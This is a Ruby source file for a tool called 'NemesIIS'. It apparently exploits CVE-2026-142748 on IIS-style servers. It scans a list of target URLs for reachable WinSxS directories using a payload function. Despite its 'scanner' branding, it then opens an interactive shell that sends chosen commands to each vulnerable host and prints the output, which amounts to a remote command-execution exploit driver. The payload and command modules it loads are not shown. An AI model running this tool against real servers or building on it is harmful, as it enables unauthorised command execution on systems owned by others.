
require "tty-prompt"

require_relative "./libs/winxdir"
require_relative "./libs/terminal"
require_relative "./libs/payload"
require_relative "./libs/commands"
require_relative "./libs/banner"

def main
  if ARGV.include?("-f")
    file_index = ARGV.index("-f")
    file_path = ARGV[file_index + 1]

    if file_path.nil? || !File.file?(file_path)
      puts "Target file not found: #{file_path}"
      return
    end

    targets = File.readlines(file_path, chomp: true)
                  .map(&:strip)
                  .reject { |line| line.empty? || line.start_with?("#") }
                  .uniq

  elsif ARGV.include?("-t")
    target_index = ARGV.index("-t")
    targets = ARGV.drop(target_index + 1)

  else
    puts "Usage:"
    puts "  ruby nemesiis.rb -t URL1 URL2"
    puts "  ruby nemesiis.rb -f targets.txt"
    return
  end

  if targets.empty?
    puts "Please provide at least one target."
    return
  end

  Banner.show(targets)

  progress = Array.new(targets.length, 0.0)
  mutex = Mutex.new

  # Scan targets concurrently
  threads = targets.each_with_index.map do |target, index|
    Thread.new do
      scan(target) do |percent|
        mutex.synchronize do
          progress[index] = percent
        end
      end
    end
  end

  # Display progress
  targets.each do |target|
    puts "#{target} (0%)"
  end

  loop do
    snapshot = mutex.synchronize { progress.dup }

    print "\e[#{targets.length}A"

    targets.each_with_index do |target, index|
      print "\e[2K"
      puts "#{target} (#{snapshot[index].round(2)}%)"
    end

    $stdout.flush

    break if threads.all? { |thread| !thread.alive? }

    sleep(0.1)
  end

  results = threads.map(&:value)

  puts "\e[32m[+] Scanning completed!\e[0m\n"

  choices = results.map do |result|
    count = result[:dirs].length

    label = if result[:error]
      "ERROR: #{result[:error]}"
    elsif count.positive?
      "Found #{count} WinSxS Dir"
    else
      "SAFE"
    end

    {
      name: "#{result[:target]} (#{label})",
      value: result,
      disabled: count.zero? ? "Unavailable" : false
    }
  end

  # Check results before adding the Exit Scanner option
  if results.all? { |result| result[:dirs].empty? && !result[:error] }
    puts "\e[32m[+] No indicators of CVE-2026-142748 (NemesIIS)"
    puts "were detected across the #{targets.length} targets.\e[0m\n\n"
  end

  choices << {
    name: "Exit Scanner",
    value: :exit
  }

  prompt = TTY::Prompt.new

  # OUTER LOOP: Target selection
  loop do
    selected_target = prompt.select(
      "Select a target:",
      choices
    )

    if selected_target == :exit
      puts "\n\e[32m[+] NemesIIS Scanner stopped successfully.\e[0m"
      break
    end

    # WinSxS selection for current target
    selected_dir = ""

    if selected_target[:dirs].any?
      dir_choices = selected_target[:dirs].map do |dir|
        {
          name: dir,
          value: dir
        }
      end

      dir_choices << {
        name: "← Go Back",
        value: :back
      }

      selected_dir = prompt.select(
        "Select a WinSxS:",
        dir_choices
      )

      next if selected_dir == :back
    else
      puts "No WinSxS directories found for this target."
      next
    end

    puts "\nSelected target: #{selected_target[:target]}"
    puts "Type 'exit' to return to target selection.\n\n"

    # INNER LOOP: Interactive terminal
    loop do
      input = terminal(COMMANDS)

      # Return to target selection
      break if input.nil? || input.strip.downcase == "exit"

      selected_command = COMMANDS.find do |cmd|
        cmd[:alias] == input
      end

      if selected_command
        response = send_payload(
          selected_target[:target],
          selected_dir,
          selected_command[:command]
        )

        if response.is_a?(Hash) && response[:status] == 200
          p extract_body(response[:body])
        else
          p "Unknown command: #{input}"
        end
      else
        p "Unknown command: #{input}"
      end

    end

    puts "\nReturning to target selection...\n\n"
  end
end

def scan(target)
  found_dirs = []
  return_status = 0

  WIN_X_DIR.each_with_index do |dir, index|
    response = send_payload(target, dir, "")

    if response.is_a?(Hash) && response[:status] == 200
      found_dirs << dir
      return_status = 200
    end

    percent = (
      (index + 1).to_f / WIN_X_DIR.length * 100
    ).round(2)

    yield percent if block_given?
  end

  {
    target: target,
    status: return_status,
    dirs: found_dirs
  }
rescue StandardError => e
  yield 100 if block_given?

  {
    target: target,
    status: nil,
    dirs: [],
    error: e.message
  }
end

main
